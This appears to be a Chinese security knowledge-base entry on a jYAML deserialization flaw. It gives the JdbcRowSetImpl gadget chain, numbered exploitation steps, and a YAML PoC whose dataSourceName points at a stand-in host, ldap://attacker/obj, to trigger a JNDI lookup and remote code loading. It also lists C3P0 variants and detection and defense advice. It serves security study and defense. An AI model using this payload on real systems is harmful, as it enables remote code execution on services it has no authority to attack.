---
id: web-java-deser-jyaml-jdbcrowset-jndi-tag
title: jYAML 反序列化：!com.sun.rowset.JdbcRowSetImpl 标签 dataSourceName/autoCommit 触发 JNDI（无 root 检查、无白名单）
type: scenario
domain: web
path: web/java/deserialization
technique: jyaml-jdbcrowset-jndi-tag
tags:
- java
- deserialization
- yaml
- jyaml
- jdbcrowset
- jndi
- unmarshalling
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1310
  verified_at: '2026-12-15T21:17:43+08:00'
  notes: 已对照原文 3.1.2 jYAML 节与 4.2/4.8/4.9 核对：!类名 标签、需 public 构造函数与 getter、不支持任意构造函数调用、不允许指定 root 类型且不检查、可用 payload JdbcRowset(4.2)/C3P0RefDS(4.8)/C3P0WrapDS(4.9)、SpringPropFac 因 getter 特殊要求不能触发、无白名单机制，均与原文一致；PoC 与原文字段一致；已把误字 typeof 修正为 任意；原文未给运行截图；无版本声明；无未验证点
url: /docs/web/java/deserialization/web-java-deser-jyaml-jdbcrowset-jndi-tag/
draft: false
kb_aliases:
- jYAML 反序列化
- jYaml JdbcRowSetImpl
- jYAML 标签 JNDI
- 废弃 YAML 库反序列化
---

## 一句话结论

jYAML（已废弃的 Java YAML 库）用 `!类名` 标签按自定义类型 unmarhsal，解析语法与 SnakeYAML 略有差别但同样允许基于属性的对象构造且不检查嵌套类型；提交 `foo: !com.sun.rowset.JdbcRowSetImpl` + `dataSourceName: ldap://attacker/obj` + `autoCommit: true`，unmarshal 时依次调用这两个属性的 setter 触发 `JdbcRowSetImpl.connect()` → `InitialContext.lookup()`，向攻击者 LDAP/RMI 服务器发起 JNDI 请求（可接远程类加载/Java 反序列化），且 jYAML 没有内置白名单机制。

## 原理

- **jYAML 的类型/属性机制**：jYAML 解析 `!类名` 标签为自定义类型；与 SnakeYAML 的差别是它不支持任意构造函数调用，而是需要一个 public 构造函数 + 相应的 getter 方法，通过 Bean 属性（setter）设置属性值——但这对 JdbcRowSetImpl 这类“属性 setter 自带副作用”的类已经足够。
- **JdbcRowSetImpl 链**：`com.sun.rowset.JdbcRowSetImpl` 来自 Oracle/OpenJDK 标准库，实现 Serializable 且有默认构造函数与 getter；`setDataSourceName(ldap://attacker/obj)` 记下 JNDI URI，随后 `setAutoCommit(true)` 触发 `connect()` → `InitialContext.lookup(URI)`，向攻击者指定的 LDAP/RMI 服务器查询；服务器返回的 Reference/ObjectFactory 可加载远程代码或触发 Java 反序列化（取决于 JDK 版本与远程代码库限制）。
- **无根类型/嵌套检查**：jYAML 不允许指定 root 类型，但“根本就没有检查”（原文），对嵌套属性类型同样不做类型白名单；任意 `!类名` 都会被实例化。
- **可用 payload 面**：JdbcRowset（marshalsec 4.2）、C3P0RefDS（4.8）、C3P0WrapDS（4.9）；由于 jYAML 需要 getter，SpringPropFac（4.10）不能触发（该利用依赖不需要 getter 的属性路径）。
- **修复/缓解**：原文称 jYAML 似乎没有提供白名单机制；项目本身已被废弃，不应再用于处理不可信 YAML。

## 触发条件

- 应用使用 jYAML 对不可信输入做 YAML unmarshal（`Yaml.load` 等）。
- 输入中可以出现 jYAML 扩展的自定义类型标签 `!类名`，且 classpath 可加载 `com.sun.rowset.JdbcRowSetImpl`（JDK 内置）或 c3p0 相关类。
- 目标 JVM 的 JNDI 可出网到攻击者 LDAP/RMI 地址（或利用方式不依赖远程代码库）。

## 利用步骤

1. 确认输入进入 jYAML 的 unmarshal 且启用自定义类型标签。
2. 构造 YAML：根节点用 `foo: !com.sun.rowset.JdbcRowSetImpl`，设置 `dataSourceName` 为攻击者 LDAP/RMI URL，`autoCommit` 为 `true`。
3. 提交后 jYAML 按属性的 setter 顺序调用：dataSourceName → autoCommit → `connect()` → JNDI lookup。
4. 在攻击者 LDAP/RMI 服务器上准备 ObjectFactory/恶意序列化返回，完成远程类加载或反序列化 RCE（视 JDK 限制）。

## PoC

```yaml
foo: !com.sun.rowset.JdbcRowSetImpl
    dataSourceName: ldap://attacker/obj
    autoCommit: true
```

（marshalsec 生成/验证的 payload 形式；原文未给完整利用运行截图。）

## 变体与关联

- 同一 payload 在 SnakeYAML 中写成 `!!com.sun.rowset.JdbcRowSetImpl`；jYAML 语法为单 `!`。
- 其它可打 payload：C3P0 JndiRefForwardingDataSource（4.8，属性 jndiName/loginTimeout）、C3P0 WrapperConnectionPoolDataSource（4.9，属性 userOverridesAsString 触发二次 Java 反序列化）。
- 同类的 Bean 属性型 YAML 库还有 YamlBeans（字段匹配 setter，限制不同）。

## 检测与防御

- 不要用 jYAML/SnakeYAML 默认方式处理不可信输入：升级/迁移到支持 SafeConstructor 或 `TagInspector` 白名单的实现；仅允许 LoaderOptions 限制可实例化类型（如 C3P0/JdbcRowSet 黑名单与类型白名单）。
- 把 YAML 当纯数据解析（禁用自定义类型标签）。
- 检测：请求中出现 `!` 自定义 tag（`[[`/`!!` 类名）特别是 `!com.sun.rowset`、`!com.mchange`；JNDI 外联审计；限制 JVM 出网。

